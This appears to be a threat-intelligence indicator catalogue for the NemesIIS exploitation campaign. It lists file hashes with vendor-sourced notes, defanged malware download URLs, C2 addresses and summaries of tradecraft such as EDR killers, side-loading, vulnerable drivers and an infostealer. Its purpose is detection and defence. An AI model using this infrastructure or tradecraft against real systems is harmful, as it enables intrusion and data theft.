- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): one of ten SHA-256 hashes of the fileless loader operator's tooling; the table does not say which file each is.

### `0d3f761873a729132988c52770e8aa379724e582bf37fc917c07e05bed1a7fa3`

type: sha256 · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): `tesst.json` miner configuration served from hxxp://134.255.225[.]217:8082/get/IQUdpHFmpA/tesst.json.

### `1a7e72ba208a6bf250530ff5b7796fda7aa23fb7db9ddcde0f894675b48529c0`

type: sha256

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): `recovery-stage.ps1`, served from 149.56.17[.]168:8384; Huntress does not describe what it does.

### `1e2d3265e4b6eb47f79a5b0aa7c81e809aece78f302b328054dce44be4e11e96`

type: sha256

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): `Administrator_svc.ps1`, served from 149.56.17[.]168:8384; Huntress does not describe what it does.

### `1f017b6c26ffc10fc4dba80fd1156573d280c58bcb1f618a47a5f5c4b6eee6e2`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence medium; Datadog IOC table (vantage not stated): "Metasploit/Meterpreter", listed as "Host communicating DLL (196[.]251[.]102[.]210)", a DLL that communicates with that host (our reading). A payload of the public Metasploit framework.

### `1f9c4147e4f47efd381759bed6b84b9d058936a0e2d07846f3264837cc1d5b0f`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: loader; first-hand, confidence high; Datadog IOC table (vantage not stated): `jer1.exe`, "WinRAR SFX + NSSM CoinMiner installer"; the network table ties it to a DNS lookup of ssl[.]aaaaaaaa[.]cyou during the `Audisrvv` NSSM miner installation. The text does not describe it.

### `222941cba90078340b4a10c8e83c43e4b12db5ff9e9eedb4cb2013a164221669`

type: sha256 · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: payload; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): SHA-256 of the second version of `beacon_src.cs`, the C# reverse beacon compiled on the victim.; VARIANT: `c8ff8924…` (Lupovis, the other version of `beacon_src.cs`)

### `29034afdc04c9ba19b0c14c4f62ac3adecebd161366f4dcb511f170b47bc4faa`

type: sha256 · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence high; Acronis IOC table: "netsvc.exe (second build)". Huntress lists the same hash served as `netsrv.exe` from 38.242.137[.]130:7000.; VARIANT: SHA-256 30f1d6969e87afd2412be26dcd1bf2327345a76f718c40bddd5691f6123d28a2 is the other build of `netsvc.exe` (Acronis)
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: miner; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): file served as `netsrv.exe` from hxxp://38.242.137[.]130:7000/get/J4I2BWp1pD/netsrv.exe. It differs from the `netsrv.exe` served from 134.255.225[.]217:8082 (SHA-256 30f1d6969e87afd2412be26dcd1bf2327345a76f718c40bddd5691f6123d28a2).; VARIANT: SHA-256 30f1d6969e87afd2412be26dcd1bf2327345a76f718c40bddd5691f6123d28a2 is also served as `netsrv.exe` (Huntress, from 134.255.225[.]217:8082); likely another build of the same miner, not stated by Huntress

### `304c528554cbe9dc262dd40cd8d1c8aeaa7fcfc748f456ea5dd86f13e7c91dd1`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Datadog IOC table (vantage not stated): "Custom Go C2 implant", observed as `1.exe` and `C:\ProgramData\windows-check-tools.exe` (the table drops the backslashes; the text gives them). Datadog says the binary was "likely" built specifically for NemesIIS: the exploit command downloads and runs `1.exe`, which copies itself to that path and connects back to the IP it was downloaded from; the network table names it RavenManagerSystemClient with C2 107.149.188[.]45.

### `30f1d6969e87afd2412be26dcd1bf2327345a76f718c40bddd5691f6123d28a2`

type: sha256 · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence high; Acronis IOC table: "netsvc.exe", the netsrv payload (not identified by Acronis). Huntress lists the same hash served as `netsrv.exe` from 134.255.225[.]217:8082.; VARIANT: SHA-256 29034afdc04c9ba19b0c14c4f62ac3adecebd161366f4dcb511f170b47bc4faa is "netsvc.exe (second build)" (Acronis)
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: miner; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): file served as `netsrv.exe` from hxxp://134.255.225[.]217:8082/get/uicaNWXeUJ/netsrv.exe. It differs from the `netsrv.exe` served from 38.242.137[.]130:7000 (SHA-256 29034afdc04c9ba19b0c14c4f62ac3adecebd161366f4dcb511f170b47bc4faa).; VARIANT: SHA-256 29034afdc04c9ba19b0c14c4f62ac3adecebd161366f4dcb511f170b47bc4faa is also served as `netsrv.exe` (Huntress, from 38.242.137[.]130:7000); likely another build of the same miner, not stated by Huntress

### `3268f269371a81dbdce8c4eedffd8817c1ec2eadec9ba4ab043cb779c2f8a5d2`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: tool; first-hand, confidence medium; Datadog IOC table (vantage not stated): "SweetPotato / SharpPotato LPE hacktool", observed as `s.exe` and `SweetPotato.exe`. A public privilege-escalation tool: a match means the tool, not NemesIIS.

### `3759c83512fb5e5012177285393a5ddcc3b221ca426373da997d5dd7dc029adb`

type: sha256 · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: loader; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): batch script `f` that installs the `netsrv` miner and its `tesst.json` config; served from hxxp://180.71.194[.]241:4999/s and hxxp://59.96.60[.]100:6767/f.

### `3942c2478e7505d4bf14cbd6d7950ae80eca21d4e074137fa564f769993391ec`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Datadog IOC table (vantage not stated): "Polygon EtherHiding C2 implant", observed as `msedge.exe` and `fontdrvhost.exe`; one of three implant hashes Datadog lists (that these three are the versions behind the swapped download URL is our reading: Datadog does not map them to the swaps, and "swapped three times" could mean four versions). Datadog says the exploit command downloads a backdoor named `msedge.exe` and saves it as `C:\windows\Temp\svchost.exe`, that in 48 hours the attacker swapped the binary behind the download URL three times (each version with fewer VirusTotal detections than the last), and that the backdoor reads its C2 domain from a Polygon smart contract through a legitimate API (EtherHiding).

### `42f6ad2519861fa5a4b95ec8bebc6f37c600c6f68acccb1410e0becf990603c7`

type: sha256 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: loader; first-hand, confidence high; Acronis IOC table (sample analysis): "decrypted second stage (memory_loader.dll), tmp<hex>.tmp", run with `rundll32` and the export `DWriteCreateFactory`; it carries a hex-encoded PE that Acronis says "appears to be" the EDR killer, mapped and started in memory, so the killer would never exist as a file on disk.

### `43bcbcbbda335064a64603f8ac884c0a603da17c0f9af088afbd420758d5b939`

type: sha256 · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: loader; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): SHA-256 of `bd.bat`, which Lupovis says holds one `certutil` download line (not quoted).

### `49802358d111c1e28a9919f50cc3e42f146381ec27bf3135c32035866ff3f377`

type: sha256 · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium)

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: loader; first-hand, confidence high; Rapid7 (sample analysis): hash of `Wmdrb`, the obfuscated PowerShell loader fetched from hxxp://38.33.137[.]165:30858/Wmdrb, which runs a shellcode runner that injects the C-09 Cobalt Strike beacon.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading); SAME-EVENT?: Acronis (via Rapid7) (Acronis repeats this value after crediting Rapid7, our reading, so not a second sighting)
- [Acronis (via Rapid7)](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: loader; relayed, confidence medium; Acronis IOC table: "Wmdrb loader (per Rapid7)", the loader fetched from hxxp://38.33.137[.]165:30858/Wmdrb; Acronis credits the hash to Rapid7.; SAME-EVENT?: Rapid7 (Acronis relays Rapid7's beacon analysis, crediting it for the payload, our reading, so the same sample and sightings)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): the SHA-256 of `Wmdrb`, the C-09 loader, as Rapid7 published it on 2026-12-09. Whether Sophos saw it in its own telemetry is unknown (our reading: possibly copied from Rapid7, so not counted as independent).; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `5ab36c116767eaae53a466fbc2dae7cfd608ed77721f65e83312037fbd57c946`

type: sha256 · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence low; Acronis IOC table (sandbox detonation and victim telemetry): "dropped driver, Lenovo BootRepair.sys (per public reporting)", written `5ab36c11...c946` in the text, whose device object lets any user terminate arbitrary processes; dropped by the WinWatchdog EDR killer. A signed vendor driver (our reading): a match shows the driver, not WinWatchdog (C-10); so generic: part of C-10, left untagged.

### `5ca0e85ccae777ee3e0ffcf3588bc7fe03229753f4e9e49331426ef7a28c1257`

type: sha256 · clusters: [C-04](clusters/C-04-nukerat-oss-bucket.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): a file hosted on the NukeRAT delivery bucket kaquanhao[.]oss-cn-hongkong[.]aliyuncs[.]com; Huntress does not name the file.

### `64e12790ce9c2034a88f5ab07bbce5ff7f44a0709e06b908a52df239b0ab8cdb`

type: sha256 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: loader; first-hand, confidence high; Acronis IOC table (sample analysis): "WINMM.dll (loader)", the unsigned 64-bit MinGW DLL the signed `zoom.exe` side-loads; its compile timestamp is forged to September 2021, it exports only `timeBeginPeriod`, `timeEndPeriod` and `timeGetTime`, copies itself, `zoom.exe` and the encrypted payload to `%APPDATA%`, registers two scheduled tasks and decrypts the second stage. Acronis says published FudCrypt YARA rules do not match it. Field Effect lists the same hash.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: loader; first-hand, confidence high; Field Effect (sample analysis, Variant E): the unsigned `WINMM.dll` from `avkiller_2d.zip` that the signed `zoom.exe` side-loads.

### `651c19579d6448c72974c71e595fd5053e633a4fbd2cf03d8f6eb1814c51cc08`

type: sha256 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress (sample analysis): SHA-256 of `payload.dat`, the bundle the SOC pulled from a ransomware incident and broke down into `task.xml`, `project.xml` and the encryptor DLL.; first seen 2026-12-12

### `65fd3e98119cdbbc9d47e6c521e35f3f382fadad31a3053bc019bdbf57ad687a`

type: sha256

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-11; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress IOC CSV (added 2026-12-11, not in the report; vantage not stated): `nms_stage.exe`. Per the CSV its C2 is 194.36.178[.]241 (including `ftp://194.36.178[.]241/upsupx3.txt`) and 193.239.166[.]54:81.

### `66b1bb67e80b9db55f091d56f42c6e4b3c6886e928cb12a9e1f98730756c1c3a`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: webshell; first-hand, confidence medium; Datadog IOC table (vantage not stated): "Public ASP command webshell", observed as `webshell.asp`. A public web shell: a match means the tool, not one actor.

### `671d8c70f9ecdc6f87dd80a526bff7cc7a0d17ed31f164cf5fe4c52764c1d371`

type: sha256 · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: payload; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): SHA-256 Lupovis lists for `SvcTelemetry.exe`. The text describes only the DLL beacon of that name, so what the EXE is is not stated.

### `70845295fef0c8939d1e3ee5700558f5a941b4fb680a1b899063cb0a26904f64`

type: sha256 · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence low; Acronis IOC table (sandbox detonation and victim telemetry): "dropped driver (BYOVD candidate)", one of three randomly named drivers the WinWatchdog EDR killer drops into the temp folder; the sandbox flagged the drivers as known vulnerable drivers that attackers load to act from the kernel. Our reading: a vulnerable driver is signed vendor software, so a match shows the driver, not WinWatchdog (C-10), and a block could break the vendor's software; so generic: part of C-10, left untagged.

### `768c0cdbdeb30c0a261eabee8286fc673a6852d18ac920bc77b0eba2c54e5075`

type: sha256 · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): one of ten SHA-256 hashes of the fileless loader operator's tooling; the table does not say which file each is.

### `79b3b8b1760bb33a4040d6c4c7d23937492cc8805c0ed0d65bd0e942ebfe633d`

type: sha256 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: encryptor; first-hand, confidence high; Huntress (sample analysis): SHA-256 of the decrypted 53,248-byte DLL `FileEncryptor20.dll`, the encryptor the loader runs with `Assembly.Load`. It is not written to disk, so expect matches in memory or in decrypted copies, not on disk.; first seen 2026-12-12

### `7ae476e5512cfc5a1b8e43047ffd4e9d04b0e5d4ba80db5e1c0f3c99f655ebfe`

type: sha256 · clusters: [C-16](clusters/C-16-finalnimagent-payload-server.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): `FinalNimAgent.exe`, served from hxxp://132.243.175[.]158:8008/FinalNimAgent.exe; Huntress gives no further description.

### `802d0178d4577b71094561bf590cb682c0fb4fcb8d5797e6ad4c2ade4f23edb9`

type: sha256 · clusters: [C-15](clusters/C-15-1ps1-python-loader.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-11; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress IOC CSV (added 2026-12-11, not in the report; vantage not stated): `1.ps1`, from 45.86.68[.]64.

### `848b00a1917641c94c516f7df6f76cd15430067227fdcb8dbefb75645c8f2259`

type: sha256

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload; first-hand, confidence high; Field Effect (payload retrieval): `cve.exe`, retrieved by Field Effect from the staging server 45.248.9[.]172; not yet analysed.

### `8524fbc0d73e711e69d60c64f1f1b7bef35c986705880643dd4d5e17779e586d`

type: sha256

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: tool; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): SHA-256 of `PrintSpoofer64.exe` (public tool) staged on 91.213.189[.]7:8899 by the C-17 operator; a match shows the tool, not this operator.

### `8f5017d7ef7275b104eb17feb92a83b93ca3fb2288541e4489fa8e03211c12e7`

type: sha256 · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): one of ten SHA-256 hashes of the fileless loader operator's tooling; the table does not say which file each is.

### `904f2ba6d5a4d7d1987170f87d21b6d8c2cb32dc17bb2a3576e168ea2fd6dbb9`

type: sha256

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): `EfsRuntime.cs.gz`, an archive with the source code of a system profiler per the IOC table, served from 149.56.17[.]168:8384.

### `90a17fd47fe1042cd86ae32fba8d9a5ccdef6162578d9c384fe534112700fb64`

type: sha256

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: tool; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): `Invoke-ConPtyShell.ps1` from GitHub (antonioCoco), a public interactive reverse-shell tool; a match shows the tool, not NemesIIS activity.

### `92e0ef107b8f1091b57d552075417d246cb2ece5abef48c85da58d63c4bb7bbd`

type: sha256 · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: loader; first-hand, confidence high; Field Effect (sample analysis): the Variant D loader script `x`, retrieved from 149.104.111[.]71 and examined without running it.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: loader; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): script `x`, which downloads `nw.exe`; served from hxxp://149.104.111[.]71/x.

### `9448ecdf33ee8eec45a7f9b77419d33fc26bede73a0e91202767f4968584e6dd`

type: sha256 · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): one of ten SHA-256 hashes of the fileless loader operator's tooling; the table does not say which file each is.

### `958313a5d79f9746dfc993f86b27f14a5b1afde8828c4ce6b1a250317eb2a93e`

type: sha256 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence high; Acronis IOC table (sample analysis): "winsvc.exe / v8agent.exe", the WinWatchdog implant, which beacons to 179.43.175[.]22 on port 443; Acronis had added it to its file-reputation blocklist by 05:35 UTC on 2026-12-10. Sophos lists a SHA-1 of `v8agent.exe` (`a6fb3861…`); the hash types differ, so the two cannot be compared.
- [Field Effect (via Blackpoint Cyber)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: payload; relayed, confidence medium; Field Effect relays Blackpoint Cyber (IOC table): SHA-256 of FleetAgent V8 (`v8agent.exe`), the Variant E payload saved as `winsvc.exe`; the same hash as Acronis's row.

### `9783cdd475c54ec21a035b5035c80329fa14be830c71c7c133de06ed98ad86d8`

type: sha256 · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence low; Acronis IOC table ("SHA-256 (not malicious)", sample analysis): genuine Zoom-signed `zoom.exe` in the WinWatchdog package, which Acronis identifies as `ZoomOutlookMAPI64.exe` 6.2.10, validly signed in November 2024; Acronis says "detect by path, do not block". It also appears in Google Threat Intelligence graphs of GCleaner, Dridex and DarkGate cases and in Ctrl-Alt-Intel's list of FudCrypt builds as FudCrypt's Zoom template, so the binary alone is a weak signal. Legitimate signed software: part of C-10, left untagged.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: tool; first-hand, confidence low; Field Effect (sample analysis, Variant E): `zoom.exe` from `avkiller_2d.zip`, carrying a signature issued to Zoom Video Communications. A legitimate signed binary abused for side-loading: a match shows this Zoom build, not malice. Part of the WinWatchdog activity (C-10), left untagged.

### `99d8cac47b4375cc521d625fdbb3ef80dd735fb0b698c79b5d43dac1fb974820`

type: sha256

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: webshell; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): ancient ASPX webshell. Update #3 says some ASPX web shells placed under web roots are very old, and its Figure 2c caption describes one whose modified date suggests it is 18 years old. An old webshell is very likely publicly circulated (our reading), so a match shows the webshell, not NemesIIS.

### `9a8e9d587b570d4074f1c8317b163aa8d0c566efd88f294d9d85bc7776352a28`

type: sha256

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: tool; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): `godpotato-net4.exe`, the public GodPotato privilege-escalation tool (Update #1 saw it in one incident's victim telemetry); a match shows the tool, not NemesIIS activity.
- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: tool; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): SHA-256 of `GodPotato-NET4.exe` (public tool) staged on 91.213.189[.]7:8899 by the C-17 operator; a match shows the tool, not this operator.

### `9b37d451a5ff56a337a5398713326e98b07f70c672e3a1fd642dfc68a016d97b`

type: sha256 · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: loader, miner; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): `agent-windows-stable`, the Rust-based third-stage dropper delivered from a Cloudflare R2 URL; it delivers an XMRig miner.

### `9bbe13477917de0d3dcc1df205f8b0e02dc718c352535782ab0eff4e4cad5364`

type: sha256 · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): one of ten SHA-256 hashes of the fileless loader operator's tooling; the table does not say which file each is.

### `9e684735a1345c850383abfafd7856d76ae00b0cc115b54e0e6a712a39bc41ab`

type: sha256 · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): one of ten SHA-256 hashes of the fileless loader operator's tooling; the table does not say which file each is.

### `a50d9954c0a50e5804065a8165b18571048160200249766bfa2f75d03c8cb6d0`

type: sha256

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress IOC table and CSV (vantage not stated): `svchost malware`. Huntress does not say whether this is the Rust Stratum relay at `C:\Windows\Temp\svchost.exe` or the `svchost.exe` on the NukeRAT delivery bucket (C-04), so it is left unclustered.

### `a7692814db37ec6303d619f95f42d0448986cd588cd896613f4cc2111a983e53`

type: sha256 · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence high; Acronis IOC table ("p.ps1 build", sample analysis): the infostealer script, a consumer stealer whose modules target passwords, cookies, autofill data, payment cards, crypto wallets, sessions, VPN and two-factor data, Discord and Roblox; it carries token-theft and SilentCleanup UAC-bypass elevation methods that need administrator rights. Run as the app pool's account, it can collect only that account's data.

### `a976f0d51770b827dc18a34203d5553d09c95834183e8a614b648ce5f8963e01`

type: sha256 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence high; Acronis IOC table (sample analysis): "config_oegzvp.tmp (encrypted second stage)", 1,629,200 bytes with entropy 8.0, which `WINMM.dll` decrypts into a 1,629,184-byte DLL named `tmp<hex>.tmp` in the temp folder. Field Effect lists the same hash.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload; first-hand, confidence high; Field Effect (sample analysis, Variant E): `config_oegzvp.tmp` from `avkiller_2d.zip`, apparently an encrypted payload.

### `b20f39fc00d242e706b6c30367ad811c676e0575050a4ec2f30104b696944b49`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: miner; first-hand, confidence medium; Datadog IOC table (vantage not stated): "XMRig Monero miner ELF", observed as `soft.elf` / `xmrig-x64`. A Linux build of the public XMRig miner: a match means the tool, not NemesIIS. Its tie to 196.251.102[.]210 rests on the network table's label "Metasploit + XMRig host" (our reading).

### `b67e9477a0abebe0d9eafdb295c6f085dd8f003f368c138e5529f9e3e728ec6a`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: loader; first-hand, confidence high; Datadog IOC table (vantage not stated): `install-1.bat`, "MinerMonitor Node.js agent + XMRig installer". Datadog says the exploit command uses a batch file that fetches Node.js from a list of legitimate Chinese mirrors, then downloads the mining fleet management agent MinerMonitor, which installs XMRig pointed at a public mining pool, adds Windows Defender exclusions for its own files and kills mining software already on the server. Sophos lists an `install-1.bat` on 182.255.88[.]100 by SHA-1 only, so the two cannot be compared (our note).

### `b97191ad4bdd5a681304d037e1d09870dca0a82a7c35f98cdc69b3b53c770410`

type: sha256

